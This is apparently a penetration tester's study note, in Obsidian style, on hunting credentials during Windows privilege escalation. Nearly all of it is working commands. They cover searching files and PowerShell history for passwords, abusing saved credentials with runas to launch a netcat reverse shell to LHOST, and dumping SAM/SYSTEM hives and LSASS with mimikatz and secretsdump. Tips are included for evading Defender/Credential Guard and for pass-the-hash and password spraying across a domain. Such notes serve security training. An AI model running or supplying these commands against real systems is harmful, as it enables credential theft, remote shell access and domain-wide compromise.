---
tags: [privesc-windows, password]
---
# Credential Hunting on Windows

> Windows scatters credentials across files, the registry, memory, and protected stores. Finding them privescs
> *this* box and unlocks lateral movement across the domain.
> Related: [[Windows PrivEsc MOC]] · [[Password Attacks MOC]] · [[AD MOC]] · [[135-139-445 - SMB]]

## Files & config
```cmd
:: Unattended install / deployment files (often plaintext or base64 admin creds):
dir /s /b C:\unattend.xml C:\Windows\Panther\Unattend.xml C:\sysprep.inf 2>nul
type C:\Windows\Panther\Unattend.xml
:: Broad search:
findstr /si password *.txt *.xml *.ini *.config *.ps1 *.bat 2>nul
dir /s /b *pass* *cred* *.kdbx *.rdp *.ppk 2>nul
```
```powershell
# PowerShell — search recursively:
Get-ChildItem -Path C:\ -Include *.xml,*.ini,*.config,*.txt -Recurse -EA SilentlyContinue |
  Select-String -Pattern "password|pwd|secret"
# PowerShell history (goldmine):
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## Credential stores
```cmd
cmdkey /list                          :: saved credentials — then reuse without knowing the password:
runas /savecred /user:DOMAIN\admin "C:\Temp\nc.exe -e cmd.exe LHOST 443"
```
- **Credential Manager / DPAPI** — `mimikatz` `dpapi::cred`, or `SharpDPAPI`.
- **Browser saved passwords** — SharpChrome / LaZagne.
- **LaZagne.exe** (`all`) — automated grab from dozens of apps (browsers, mail, wifi, DBs, memory).

## Autologon (registry)
```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
:: DefaultUserName / DefaultPassword in plaintext
```

## Dump local hashes (need admin/SYSTEM or SeBackup)
Once elevated (or with SeBackupPrivilege), grab the SAM & SYSTEM hives → local account NT hashes:
```cmd
reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save
```
Offline on Kali:
```bash
impacket-secretsdump -sam sam.save -system system.save LOCAL
```
Or live with mimikatz (SYSTEM):
```
privilege::debug
sekurlsa::logonpasswords      :: plaintext/hashes from LSASS memory
lsadump::sam
```
Remotely with creds: `impacket-secretsdump DOMAIN/user:pass@$IP`. → [[135-139-445 - SMB]]

## SeBackupPrivilege path (read protected files without admin)
With SeBackupPrivilege you can copy the SAM/SYSTEM hives (or `ntds.dit` on a DC) even though ACLs deny it:
```cmd
:: via robocopy /b (backup mode) or diskshadow to snapshot, then reg save from the shadow
```
Then secretsdump the hives → NT hashes → pass-the-hash / crack. → [[Password Attacks MOC]] · [[AD MOC]]

## What to do with found creds
- **Pass-the-hash / crack** the NT hash → reuse. → [[Password Attacks MOC]]
- Try creds on **WinRM/SMB/RDP** locally and on **every other host** (reuse!). → [[5985 - WinRM]]
- Domain creds → spray the domain, look for admin access, feed BloodHound. → [[AD MOC]]

## Pitfalls  #rabbit-hole
- Reading only obvious file types — check `.ps1`, `.bat`, `.rdp`, `.ppk`, `.kdbx`, scheduled-task XML, IIS
  `web.config` (connection strings).
- Dumping LSASS but Defender/Credential Guard blocks it — use `comsvcs.dll` minidump or SeBackup route.
- Finding a hash and not trying **pass-the-hash** (you often don't need to crack it). → [[Password Attacks MOC]]
